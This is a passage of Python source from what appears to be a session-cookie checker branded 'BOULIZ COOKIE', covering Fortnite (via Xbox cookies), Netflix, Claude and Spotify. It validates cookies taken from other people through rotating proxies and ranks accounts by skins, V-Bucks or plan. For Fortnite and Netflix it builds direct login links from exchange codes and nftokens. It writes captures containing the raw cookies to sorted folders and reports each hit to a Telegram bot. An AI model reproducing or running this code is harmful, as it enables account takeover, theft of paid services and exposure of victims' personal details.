                    out["last_played"] = lm.split("T")[0]

        u = host + FORTNITE_PROFILE_PATH.format(acct=account_id, pid="common_core")
        j = _fortnite_fetch(session, u, method="POST", token=access_token)
        if j:
            for ch in (j.get("profileChanges") or []):
                for _, it in (((ch.get("profile", {}) or {}).get("items", {}) or {})).items():
                    if it.get("templateId", "").startswith("Currency:Mtx"):
                        try:
                            out["vbucks"] += int(it.get("quantity", 0))
                        except Exception:
                            pass

    stw_url = f"https://entitlement-public-service-prod08.ol.epicgames.com/entitlement/api/account/{account_id}/entitlements"
    try:
        r = session.get(stw_url, headers={"Authorization": f"Bearer {access_token}"}, timeout=20)
        if r.status_code == 200:
            t = r.text
            out["stw"] = ("Fortnite_Founder" in t or "SaveTheWorld" in t or "Fortnite:SaveTheWorld" in t)
    except Exception:
        pass

    out["skin_count"] = len(set(out["skins"]))
    if len(out["og_skins"]) > 0 or len(out["exclusive_skins"]) > 0 or out["skin_count"] >= 100 or out["vbucks"] >= 1000:
        code = get_exchange_code(session, access_token)
        if code:
            out["exchange_code"] = code
            inner = urllib.parse.quote(urllib.parse.quote("https://www.epicgames.com/account/personal?mode=game"))
            outer = urllib.parse.quote("https://accounts.epicgames.com/auth/callback?redirectUrl=") + inner
            out["login_url"] = f"https://www.epicgames.com/id/exchange?exchangeCode={code}&redirectUrl={outer}"
    return out


def check_one_fortnite_cookie(path: str, raw_content: str, proxy: dict[str, str] | None = None) -> dict:
    filename = os.path.basename(path)
    muid, authp, email, country = parse_xbox_cookies(raw_content)
    if not muid or not authp:
        return {"status": "Bad", "filename": filename, "reason": "Missing MUID/__Host-MSAAUTHP"}
    session = _make_fn_session(proxy)
    xbox_code = get_xbox_oauth_code(session, muid, authp)
    if not xbox_code:
        return {"status": "Bad", "filename": filename, "reason": "No Epic OAuth code (cookie expired / 2FA needed)"}
    epic = exchange_xbox_for_epic(session, xbox_code)
    if not epic or not epic.get("access_token"):
        return {"status": "Bad", "filename": filename, "reason": "Epic token exchange failed"}
    fn = get_fortnite_profile_data(session, epic["account_id"], epic["access_token"])
    return {
        "status": "Hit", "filename": filename, "email": email, "country": country,
        "epic_email": fn["epic_email"], "display_name": fn["display_name"] or epic["display_name"],
        "skin_count": fn.get("skin_count", 0), "vbucks": fn["vbucks"], "stw": fn["stw"],
        "tfa": fn["tfa_enabled"], "email_verified": fn["email_verified"], "last_played": fn["last_played"],
        "og_skins": fn["og_skins"], "exclusive_skins": fn["exclusive_skins"],
        "exchange_code": fn["exchange_code"], "login_url": fn["login_url"], "raw_content": raw_content,
    }


def run_full_fortnite_checker(cookie_source: str, num_threads: int, config: dict, stop_event: threading.Event, log_fn, stats_fn) -> dict:
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = os.path.join("Results", f"Fortnite_Captures_{timestamp}")
    os.makedirs(out_dir, exist_ok=True)
    if not HAS_CFFI:
        log_fn("[!] Note: 'curl_cffi' not installed. Falling back to standard requests.")
    tasks = _build_tasks_from_source(cookie_source, "Cookie", log_fn)
    total = len(tasks)
    log_fn(f"[*] Loaded {total} Fortnite cookie entries. Starting verification...")
    proxies_list = load_active_proxies(config)
    stats = {"Hits": 0, "10Plus": 0, "1KVB": 0, "OG": 0, "Excl": 0, "Bad": 0}
    lock = threading.Lock()

    def _process(idx_and_task):
        worker_idx, task = idx_and_task
        if stop_event.is_set():
            return
        proxy = get_proxy_dict(proxies_list, worker_idx) if proxies_list else None
        res = check_one_fortnite_cookie(task["path"], task["content"], proxy)
        if res["status"] == "Hit":
            sc, vb = res["skin_count"], res["vbucks"]
            has_og, has_excl = len(res["og_skins"]) > 0, len(res["exclusive_skins"]) > 0
            with lock:
                stats["Hits"] += 1
                if sc >= 10:
                    stats["10Plus"] += 1
                if vb >= 1000:
                    stats["1KVB"] += 1
                if has_og:
                    stats["OG"] += 1
                if has_excl:
                    stats["Excl"] += 1
                stats_fn(dict(stats))
            log_msg = f"[+] FN HIT â€” {res['filename']} | {res['display_name']} | Skins: {sc} | VB: {vb} | STW: {res['stw']}"
            if res["login_url"]:
                log_msg += f"\n    Login URL: {res['login_url']}"
            log_fn(log_msg)
            if has_og:
                sub_folder = os.path.join(out_dir, "OG_Skins")
            elif has_excl:
                sub_folder = os.path.join(out_dir, "Exclusive_Skins")
            elif vb >= 1000:
                sub_folder = os.path.join(out_dir, "1K_VBucks")
            elif sc >= 100:
                sub_folder = os.path.join(out_dir, "100Plus")
            elif sc >= 50:
                sub_folder = os.path.join(out_dir, "50Plus")
            elif sc >= 10:
                sub_folder = os.path.join(out_dir, "10Plus")
            else:
                sub_folder = os.path.join(out_dir, "Standard")
            os.makedirs(sub_folder, exist_ok=True)
            safe_name = "".join(c if c.isalnum() else "_" for c in (res["display_name"] or "fn"))[:35] or "fn"
            hit_file = os.path.join(sub_folder, f"{safe_name}_{random.randint(1000, 9999)}.txt")
            out_lines = [
                "=== BOULIZ COOKIE FORTNITE CAPTURE ===",
                f"Email         : {res['email']}", f"Epic Email    : {res['epic_email']}",
                f"Display Name  : {res['display_name']}", f"Country       : {res['country']}",
                f"2FA           : {res['tfa']}", f"Email Verified: {res['email_verified']}",
                f"V-Bucks       : {res['vbucks']}", f"Skins         : {res['skin_count']}",
                f"STW           : {res['stw']}", f"Last Played   : {res['last_played']}",
            ]
            if has_og:
                out_lines.append(f"OG Skins      : {', '.join(res['og_skins'])}")
            if has_excl:
                out_lines.append(f"Exclusive     : {', '.join(res['exclusive_skins'])}")
            if res["login_url"]:
                out_lines.append(f"Login Link    : {res['login_url']}")
            out_lines.extend([
                f"Captured By   : {XBOX_CREDIT}", "â”€" * 50,
                "[COOKIES FOR WEB LOGIN]", XBOX_CLOUD_NAME, XBOX_LINK, "",
                "â€“ Name: (From Cookie)", f"â€“ Email: {res['email']}", "â€“ Inbox: N/A", f"â€“ Country: {res['country']}", "",
            ])
            for line in res["raw_content"].splitlines():
                if line.strip() and not line.startswith("#"):
                    out_lines.append(line)
            out_lines.append("=" * 50)
            with open(hit_file, "w", encoding="utf-8") as f:
                f.write("\n".join(out_lines))
            with lock:
                with open(os.path.join(out_dir, "All_Fortnite_Hits.txt"), "a", encoding="utf-8") as master_f:
                    master_f.write(f"{res['email']} | {res['display_name']} | Skins: {sc} | VB: {vb} | STW: {res['stw']} | {XBOX_LINK}\n")
            tg_summary = (
                f"â€¢ Email: {res['email']}\nâ€¢ Display Name: {res['display_name']}\nâ€¢ Skins: {sc}\n"
                f"â€¢ V-Bucks: {vb}\nâ€¢ STW: {res['stw']}\nâ€¢ 2FA: {res['tfa']}\nâ€¢ Country: {res['country']}"
            )
            if res["login_url"]:
                tg_summary += f"\nâ€¢ Login URL: {res['login_url']}"
            send_user_telegram_hit(config, "Fortnite", tg_summary, hit_file)
        else:
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))

    pool_size = min(max(1, num_threads), max(1, total))
    with ThreadPoolExecutor(max_workers=pool_size) as pool:
        futs = [pool.submit(_process, (i, t)) for i, t in enumerate(tasks)]
        for fut in as_completed(futs):
            if stop_event.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
    log_fn(f"\n[+] Fortnite Checker Session Completed. Hits saved to: {out_dir}")
    return stats


LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {name.lower(): name for name in ALL_NETFLIX_COOKIE_NAMES}


def is_netflix_domain(domain):
    normalized = str(domain or "").strip()
    if normalized.startswith("#HttpOnly_"):
        normalized = normalized[len("#HttpOnly_"):]
    return "netflix." in normalized.lower()


def canonicalize_netflix_cookie_name(name):
    normalized = str(name or "").strip()
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(normalized.lower(), normalized)


def has_required_netflix_cookies(cookie_dict):
    return isinstance(cookie_dict, dict) and all(bool(cookie_dict.get(n)) for n in LOGIN_REQUIRED_NETFLIX_COOKIES)


def is_netflix_cookie_entry(domain, name):
    return canonicalize_netflix_cookie_name(name) in ALL_NETFLIX_COOKIE_NAMES or is_netflix_domain(domain)


def split_netscape_cookie_columns(line):
    stripped = line.strip()
    if not stripped or (stripped.startswith("#") and not stripped.startswith("#HttpOnly_")):
        return []
    if stripped.startswith("#HttpOnly_"):
        stripped = stripped[len("#HttpOnly_"):]
    parts = stripped.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", stripped, maxsplit=6)
    return parts if len(parts) >= 7 else []


def is_netscape_cookie_line(line):
    parts = split_netscape_cookie_columns(line)
    if len(parts) < 7 or parts[1].upper() not in ("TRUE", "FALSE") or parts[3].upper() not in ("TRUE", "FALSE"):
        return False
    return bool(re.match(r"^-?\d+(?:\.\d+)?$", parts[4].strip()))


def extract_netscape_entries(raw_text):
    entries = []
    for idx, line in enumerate(raw_text.splitlines()):
        if not is_netscape_cookie_line(line):
            continue
        parts = split_netscape_cookie_columns(line)
        domain, name = parts[0], canonicalize_netflix_cookie_name(parts[5])
        if not is_netflix_cookie_entry(domain, name):
            continue
        entries.append({
            "domain": domain.replace("#HttpOnly_", "", 1),
            "tail_match": "TRUE" if parts[1].upper() == "TRUE" else "FALSE",
            "path": parts[2], "secure": "TRUE" if parts[3].upper() == "TRUE" else "FALSE",
            "expires": parts[4].strip(), "name": name, "value": parts[6], "position": idx,
        })
    return entries


def extract_json_entries(content):
    try:
        data = json.loads(content)
    except Exception:
        return []
    if isinstance(data, dict):
        data = data.get("cookies") or data.get("items") or [data]
    if not isinstance(data, list):
        return []
    entries = []
    for idx, cookie in enumerate(data):
        if not isinstance(cookie, dict):
            continue
        domain = cookie.get("domain", "")
        name = canonicalize_netflix_cookie_name(cookie.get("name", ""))
        if not is_netflix_cookie_entry(domain, name):
            continue
        entries.append({
            "domain": str(domain), "tail_match": "TRUE" if str(domain).startswith(".") else "FALSE",
            "path": cookie.get("path", "/"), "secure": "TRUE" if cookie.get("secure", False) else "FALSE",
            "expires": str(cookie.get("expirationDate", cookie.get("expiration", 0))),
            "name": name, "value": str(cookie.get("value", "")), "position": idx,
        })
    return entries


def extract_raw_entries(raw_text):
    pattern = re.compile(
        rf"(?:['\"])?(?P<name>{'|'.join(sorted((re.escape(n) for n in ALL_NETFLIX_COOKIE_NAMES), key=len, reverse=True))})(?:['\"])?"
        r"\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)",
        re.IGNORECASE,
    )
    entries = []
    for idx, match in enumerate(pattern.finditer(raw_text)):
        name = canonicalize_netflix_cookie_name(match.group("name"))
        entries.append({
            "domain": ".netflix.com", "tail_match": "TRUE", "path": "/",
            "secure": "TRUE" if name == "SecureNetflixId" else "FALSE",
            "expires": "0", "name": name, "value": match.group("value").strip(",'\n\""), "position": idx,
        })
    return entries


def format_netscape_entry(e):
    return f"{e['domain']}\t{e['tail_match']}\t{e['path']}\t{e['secure']}\t{e['expires']}\t{e['name']}\t{e['value']}"


def cookies_dict_from_netscape(text):
    d = {}
    for line in text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            d[canonicalize_netflix_cookie_name(parts[5])] = parts[6]
    return d


def extract_netflix_cookie_bundles(content):
    for extractor in (extract_json_entries, extract_netscape_entries, extract_raw_entries):
        entries = extractor(content)
        if entries:
            by_name = {}
            for e in entries:
                by_name.setdefault(e["name"], []).append(e)
            count = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
            bundles = []
            for i in range(count):
                sel = sorted([lst[i] if i < len(lst) else lst[0] for lst in by_name.values()], key=lambda x: x["position"])
                txt = "\n".join(format_netscape_entry(x) for x in sel)
                bundles.append({"index": i + 1, "total": count, "netscape_text": txt, "cookies": cookies_dict_from_netscape(txt)})
            return bundles
    return []


def create_nftoken(cookie_dict, proxy=None):
    netflix_id = cookie_dict.get("NetflixId")
    if not netflix_id:
        return None
    cookie_str = f"NetflixId={netflix_id}"
    if cookie_dict.get("SecureNetflixId"):
        cookie_str += f"; SecureNetflixId={cookie_dict['SecureNetflixId']}"
    try:
        r = requests.get(
            "https://ios.prod.ftl.netflix.com/iosui/user/15.48",
            params={"appVersion": "15.48.1", "device_type": "NFAPPL-02-", "idiom": "phone", "responseFormat": "json", "path": '["account","token","default"]'},
            headers={"User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5)", "Cookie": cookie_str},
            proxies=proxy,
            timeout=12,
            verify=False,
        )
        if r.status_code == 200:
            token = (((((r.json().get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})).get("token")
            if token:
                return token
    except Exception:
        pass
    return None


def extract_netflix_info(response_text):
    info = {}
    patterns = {
        "accountOwnerName": [r'"accountOwnerName"\s*:\s*"([^"]+)"', r'"firstName"\s*:\s*"([^"]+)"'],
        "email": [r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"'],
        "countryOfSignup": [r'"countryOfSignup"\s*:\s*"([^"]+)"', r'"currentCountry"\s*:\s*"([^"]+)"'],
        "localizedPlanName": [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"'],
        "planPrice": [r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"formattedPrice"\s*:\s*"([^"]+)"'],
        "videoQuality": [r'"videoQuality"\s*:\s*"([^"]+)"'],
        "maxStreams": [r'"maxStreams"\s*:\s*"?([0-9]+)"?'],
    }
    for key, plist in patterns.items():
        for pat in plist:
            m = re.search(pat, response_text)
            if m:
                info[key] = m.group(1)
                break
    hold_match = re.search(r'"isUserOnHold"\s*:\s*(true|false)', response_text) or re.search(r'"holdStatus"\s*:\s*(true|false)', response_text)
    if hold_match:
        info["onHold"] = hold_match.group(1).lower() == "true"
    return info


def derive_netflix_plan_info(info):
    plan = str(info.get("localizedPlanName", "")).lower()
    if "premium" in plan or "uhd" in plan or str(info.get("maxStreams")) == "4":
        return "Premium"
    if "standard" in plan or str(info.get("maxStreams")) == "2":
        return "Standard"
    return "Basic"


def run_full_netflix_checker(cookie_source, num_threads, config, stop_event, log_fn, stats_fn):
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = os.path.join("Results", f"Netflix_Captures_{timestamp}")
    os.makedirs(out_dir, exist_ok=True)
    tasks = []
    for item in _build_tasks_from_source(cookie_source, "Cookie", log_fn):
        for b in extract_netflix_cookie_bundles(item["content"]):
            tasks.append({"filename": os.path.basename(item["path"]), "bundle": b})
    total = len(tasks)
    log_fn(f"[*] Loaded {total} Netflix cookies. Starting verification...")
    proxies_list = load_active_proxies(config)
    stats = {"Premium": 0, "Standard": 0, "Basic": 0, "Bad": 0}
    lock = threading.Lock()

    def _process(idx_and_task):
        worker_idx, task = idx_and_task
        if stop_event.is_set():
            return
        b = task["bundle"]
        cookies = b["cookies"]
        if not has_required_netflix_cookies(cookies):
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))
            log_fn(f"[-] Bad / Missing Cookie: {task['filename']}")
            return
        session = requests.Session()
        session.cookies.update(cookies)
        proxy = get_proxy_dict(proxies_list, worker_idx) if proxies_list else None
        try:
            r = session.get(
                "https://www.netflix.com/account/membership",
                headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"},
                proxies=proxy,
                timeout=15,
            )
            if r.status_code == 200 and ("account" in r.text.lower() or "membership" in r.text.lower() or "localizedPlanName" in r.text):
                info = extract_netflix_info(r.text)
                if info.get("onHold", False):
                    with lock:
                        stats["Bad"] += 1
                        stats_fn(dict(stats))
                    log_fn(f"[-] Skipped (Account on Hold): {task['filename']}")
                    return
                plan_label = derive_netflix_plan_info(info)
                with lock:
                    stats[plan_label] = stats.get(plan_label, 0) + 1
                    stats_fn(dict(stats))
                nftoken = create_nftoken(cookies, proxy)
                pc_url = f"https://www.netflix.com/login?nftoken={nftoken}" if nftoken else "N/A"
                phone_url = f"https://www.netflix.com/ioslogin?nftoken={nftoken}" if nftoken else "N/A"
                log_fn(f"[+] NETFLIX HIT [{plan_label}] â€” {task['filename']} | Country: {info.get('countryOfSignup', 'US')}")
                sub_folder = os.path.join(out_dir, plan_label)
                os.makedirs(sub_folder, exist_ok=True)
                hit_file = os.path.join(sub_folder, f"{info.get('countryOfSignup', 'US')}_{random.randint(1000,9999)}.txt")
                capture_content = (
                    f"=== BOULIZ COOKIE NETFLIX FULL CAPTURE ===\n"
                    f"Plan: {plan_label}\nCountry: {info.get('countryOfSignup', 'N/A')}\n"
                    f"Email: {info.get('email', 'N/A')}\nOwner Name: {info.get('accountOwnerName', 'N/A')}\n"
                    f"Max Streams: {info.get('maxStreams', 'N/A')}\nVideo Quality: {info.get('videoQuality', 'N/A')}\n"
                    f"Price: {info.get('planPrice', 'N/A')}\n\n--- LOGIN LINKS ---\n"
                    f"PC Login URL: {pc_url}\nPhone Login URL: {phone_url}\n\n--- NETSCAPE COOKIES ---\n{b['netscape_text']}"
                )
                with open(hit_file, "w", encoding="utf-8") as out:
                    out.write(capture_content)
                send_user_telegram_hit(config, "Netflix", f"â€¢ Plan: {plan_label}\nâ€¢ Country: {info.get('countryOfSignup', 'N/A')}\nâ€¢ Email: {info.get('email', 'N/A')}\nâ€¢ PC URL: {pc_url}", hit_file)
            else:
                with lock:
                    stats["Bad"] += 1
                    stats_fn(dict(stats))
                log_fn(f"[-] Expired Netflix Cookie: {task['filename']}")
        except Exception as ex:
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))
            log_fn(f"[!] Error on {task['filename']}: {ex}")

    pool_size = min(max(1, num_threads), max(1, total))
    with ThreadPoolExecutor(max_workers=pool_size) as pool:
        futs = [pool.submit(_process, (i, t)) for i, t in enumerate(tasks)]
        for fut in as_completed(futs):
            if stop_event.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
    log_fn("\n[+] Netflix Checker Session Completed.")
    return stats


CLAUDE_BASE_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
    "referer": "https://claude.ai/",
    "origin": "https://claude.ai",
}


def parse_claude_cookies(raw):
    raw = raw.strip()
    if raw.startswith("["):
        try:
            arr = json.loads(raw)
            if isinstance(arr, list):
                return {c["name"]: str(c.get("value", "")) for c in arr if isinstance(c, dict) and c.get("name")}
        except Exception:
            pass
    out, is_ns = {}, False
    for line in raw.splitlines():
        line = line.strip()
        if not line:
            continue
        if line.startswith("#HttpOnly_"):
            line = line[10:]
        elif line.startswith("#"):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5]:
            is_ns = True
            out[p[5]] = p[6]
    if is_ns:
        return out
    if "=" in raw and "\n" not in raw:
        for part in raw.split(";"):
            if "=" in part:
                k, _, v = part.strip().partition("=")
                if k.strip():
                    out[k.strip()] = v.strip()
        return out
    return {}


def detect_claude_plan(capabilities):
    caps = [c.lower() for c in (capabilities or [])]
    if "raven" in caps:
        return "Team", True
    if "claude_max" in caps:
        return "Max", True
    if "claude_pro" in caps:
        return "Pro", True
    return "Free", False


def fetch_claude_account(session, cookies, proxy=None):
    info = {"logged_in": False, "email": None, "name": None, "plan_label": "Free", "is_pro": False, "org": None, "org_role": None, "capabilities": []}
    try:
        r = session.get("https://claude.ai/", headers={**CLAUDE_BASE_HEADERS, "Accept": "text/html"}, proxies=proxy, timeout=15, allow_redirects=True)
        if "login" in r.url or r.status_code in (401, 403) or r.status_code != 200:
            return info
    except Exception:
        return info
    try:
        r = session.get("https://claude.ai/api/account", headers=CLAUDE_BASE_HEADERS, proxies=proxy, timeout=15, allow_redirects=False)
        if r.status_code == 200 and isinstance(r.json(), dict):
            data = r.json()
            info["logged_in"] = True
            info["email"] = data.get("email_address")
            info["name"] = data.get("full_name") or data.get("display_name")
            memberships = data.get("memberships", [])
            if memberships:
                last_org_id = cookies.get("lastActiveOrg", "")
                active = next((m for m in memberships if (m.get("organization", {}).get("uuid", "") == last_org_id or m.get("organization", {}).get("id", "") == last_org_id)), memberships[0])
                org = active.get("organization", {})
                info["org"] = org.get("name")
                info["org_role"] = active.get("role")
                caps = org.get("capabilities", [])
                info["capabilities"] = caps
                info["plan_label"], info["is_pro"] = detect_claude_plan(caps)
    except Exception:
        pass
    if not info.get("org"):
        try:
            r = session.get("https://claude.ai/api/organizations", headers=CLAUDE_BASE_HEADERS, proxies=proxy, timeout=12)
            if r.status_code == 200 and isinstance(r.json(), list) and r.json():
                info["logged_in"] = True
                org = r.json()[0]
                info["org"] = org.get("name")
                info["org_role"] = org.get("role") or org.get("my_role")
                caps = org.get("capabilities", [])
                if caps:
                    info["plan_label"], info["is_pro"] = detect_claude_plan(caps)
        except Exception:
            pass
    return info


def run_full_claude_checker(cookie_source, num_threads, config, stop_event, log_fn, stats_fn):
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = os.path.join("Results", f"Claude_Captures_{timestamp}")
    os.makedirs(out_dir, exist_ok=True)
    tasks = [{"filename": os.path.basename(item["path"]), "content": item["content"]} for item in _build_tasks_from_source(cookie_source, "Cookie", log_fn)]
    total = len(tasks)
    log_fn(f"[*] Loaded {total} Claude files. Starting verification...")
    proxies_list = load_active_proxies(config)
    stats = {"Pro": 0, "Free": 0, "Bad": 0}
    lock = threading.Lock()

    def _process(idx_and_task):
        worker_idx, task = idx_and_task
        if stop_event.is_set():
            return
        raw = task["content"]
        cookies = parse_claude_cookies(raw)
        if not cookies:
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))
            log_fn(f"[-] Bad Claude Cookie Parse: {task['filename']}")
            return
        session = requests.Session()
        for k, v in cookies.items():
            session.cookies.set(k, v, domain=".claude.ai", path="/")
        session.verify = False
        proxy = get_proxy_dict(proxies_list, worker_idx) if proxies_list else None
        try:
            info = fetch_claude_account(session, cookies, proxy)
            if info.get("logged_in"):
                is_pro = info.get("is_pro", False)
                plan_lbl = info.get("plan_label", "Free")
                with lock:
                    stats["Pro" if is_pro else "Free"] += 1
                    stats_fn(dict(stats))
                log_fn(f"[+] CLAUDE HIT [{plan_lbl}] â€” {task['filename']} | Email: {info.get('email', 'N/A')}")
                sub_folder = os.path.join(out_dir, plan_lbl.lower())
                os.makedirs(sub_folder, exist_ok=True)
                hit_file = os.path.join(sub_folder, f"claude_{random.randint(1000,9999)}.txt")
                capture_content = (
                    f"=== BOULIZ COOKIE CLAUDE FULL CAPTURE ===\nName: {info.get('name', 'N/A')}\n"
                    f"Email: {info.get('email', 'N/A')}\nPlan: {plan_lbl}\nOrganization: {info.get('org', 'N/A')}\n"
                    f"Role: {info.get('org_role', 'N/A')}\nCapabilities: {', '.join(info.get('capabilities', [])) or 'N/A'}\n"
                    f"Pro: {'Yes' if is_pro else 'No'}\n\n--- RAW COOKIES ---\n{raw}"
                )
                with open(hit_file, "w", encoding="utf-8") as out:
                    out.write(capture_content)
                send_user_telegram_hit(config, "Claude", f"â€¢ Plan: {plan_lbl}\nâ€¢ Email: {info.get('email', 'N/A')}\nâ€¢ Org: {info.get('org', 'N/A')}", hit_file)
            else:
                with lock:
                    stats["Bad"] += 1
                    stats_fn(dict(stats))
                log_fn(f"[-] Expired Claude Cookie: {task['filename']}")
        except Exception as ex:
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))
            log_fn(f"[!] Claude Error on {task['filename']}: {ex}")

    pool_size = min(max(1, num_threads), max(1, total))
    with ThreadPoolExecutor(max_workers=pool_size) as pool:
        futs = [pool.submit(_process, (i, t)) for i, t in enumerate(tasks)]
        for fut in as_completed(futs):
            if stop_event.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
    log_fn("\n[+] Claude Checker Session Completed.")
    return stats


def convert_json_to_netscape_spotify(json_data):
    return "\n".join(
        f"{c.get('domain', '')}\t{'TRUE' if str(c.get('domain', '')).startswith('.') else 'FALSE'}\t"
        f"{c.get('path', '/')}\t{'TRUE' if c.get('secure', False) else 'FALSE'}\t"
        f"{c.get('expirationDate', 0)}\t{c.get('name', '')}\t{c.get('value', '')}"
        for c in json_data
    )


def is_netscape_cookie_line_spotify(line):
    parts = line.strip().split("\t")
    if len(parts) < 7 or parts[1].upper() not in ("TRUE", "FALSE") or parts[3].upper() not in ("TRUE", "FALSE"):
        return False
    return bool(re.match(r"^-?\d+$", parts[4].strip()))


def normalize_netscape_spotify(raw_text):
    return "\n".join(line.strip() for line in raw_text.splitlines() if is_netscape_cookie_line_spotify(line))


def cookies_dict_from_spotify_netscape(netscape_text):
    return {p[5]: p[6] for p in (line.strip().split("\t") for line in netscape_text.splitlines()) if len(p) >= 7}


def infer_spotify_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    name = plan_name.strip().lower()
    for k in ("free", "family", "duo", "premium"):
        if k in name:
            return k
    return "unknown"


def parse_spotify_overview(source):
    combined = f"{source}\n"
    logged_in = ('loggedIn\\":true' in source) or ('"loggedIn":true' in source) or ('"isLoggedInUser":true' in source)
    plan_match = re.search(r'planName\\":\\"([^"]+)', combined) or re.search(r'"planName":"([^"]+)"', combined)
    plan_str = plan_match.group(1) if plan_match else "Premium"
    country_match = re.search(r'country\\":\\"([A-Za-z]{2})', combined) or re.search(r'"country":"([A-Za-z]{2})"', combined)
    email_match = re.search(r'email\\":\\"([^"]+)', combined) or re.search(r'"email":"([^"]+)"', combined)
    is_master = re.search(r'isMaster\\":(true|false)', combined, re.IGNORECASE)
    return {
        "loggedIn": logged_in,
        "currentPlan": infer_spotify_plan_key(plan_str),
        "planName": plan_str,
        "country": country_match.group(1).upper() if country_match else "US",
        "email": email_match.group(1) if email_match else "",
        "isSubAccount": not (is_master and is_master.group(1).lower() == "true"),
    }


def get_spotify_account_data(session, proxy=None):
    headers = {"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8", "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0", "X-Requested-With": "XMLHttpRequest"}
    try:
        resp = session.get("https://www.spotify.com/us/account/overview/", headers=headers, proxies=proxy, timeout=20)
        if resp.status_code == 200:
            data = parse_spotify_overview(resp.text)
            if data["loggedIn"]:
                return data, 200
        return None, resp.status_code
    except Exception:
        return None, 500


def run_spotify_checker(cookie_source, num_threads, config, stop_event, log_fn, stats_fn):
    requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_dir = os.path.join("Results", f"Spotify_Captures_{timestamp}")
    os.makedirs(out_dir, exist_ok=True)
    tasks = [{"filename": os.path.basename(item["path"]), "content": item["content"]} for item in _build_tasks_from_source(cookie_source, "Cookie", log_fn)]
    total = len(tasks)
    log_fn(f"[*] Loaded {total} Spotify files. Starting verification...")
    proxies_list = load_active_proxies(config)
    stats = {"Premium": 0, "Family": 0, "Duo": 0, "Free": 0, "Bad": 0}
    lock = threading.Lock()

    def _process(idx_and_task):
        worker_idx, task = idx_and_task
        if stop_event.is_set():
            return
        raw = task["content"]
        try:
            try:
                ns_text = convert_json_to_netscape_spotify(json.loads(raw))
            except Exception:
                ns_text = normalize_netscape_spotify(raw)
            cookies = cookies_dict_from_spotify_netscape(ns_text)
        except Exception:
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))
            log_fn(f"[-] Bad Spotify Cookie Parse: {task['filename']}")
            return
        session = requests.Session()
        session.cookies.update(cookies)
        proxy = get_proxy_dict(proxies_list, worker_idx) if proxies_list else None
        try:
            data, code = get_spotify_account_data(session, proxy)
            if code == 200 and data:
                pkey = data.get("currentPlan", "premium")
                category = {"family": "Family", "duo": "Duo", "free": "Free"}.get(pkey, "Premium")
                with lock:
                    stats[category] = stats.get(category, 0) + 1
                    stats_fn(dict(stats))
                log_fn(f"[+] SPOTIFY HIT [{category}] â€” {task['filename']} | Email: {data.get('email', 'N/A')}")
                sub_folder = os.path.join(out_dir, category)
                os.makedirs(sub_folder, exist_ok=True)
                hit_file = os.path.join(sub_folder, f"spotify_{random.randint(1000,9999)}.txt")
                capture_content = (
                    f"=== BOULIZ COOKIE SPOTIFY FULL CAPTURE ===\nPlan: {data.get('planName', category)}\n"
                    f"Email: {data.get('email', 'N/A')}\nCountry: {data.get('country', 'US')}\n"
                    f"Owner: {'True' if not data.get('isSubAccount') else 'False'}\n\n--- NETSCAPE COOKIES ---\n{ns_text}"
                )
                with open(hit_file, "w", encoding="utf-8") as out:
                    out.write(capture_content)
                send_user_telegram_hit(config, "Spotify", f"â€¢ Plan: {data.get('planName', category)}\nâ€¢ Email: {data.get('email', 'N/A')}\nâ€¢ Country: {data.get('country', 'US')}", hit_file)
            else:
                with lock:
                    stats["Bad"] += 1
                    stats_fn(dict(stats))
                log_fn(f"[-] Expired Spotify Cookie: {task['filename']}")
        except Exception as ex:
            with lock:
                stats["Bad"] += 1
                stats_fn(dict(stats))
            log_fn(f"[!] Spotify Error on {task['filename']}: {ex}")

    pool_size = min(max(1, num_threads), max(1, total))
    with ThreadPoolExecutor(max_workers=pool_size) as pool:
        futs = [pool.submit(_process, (i, t)) for i, t in enumerate(tasks)]
        for fut in as_completed(futs):
            if stop_event.is_set():
                break
            try:
                fut.result()
            except Exception:
                pass
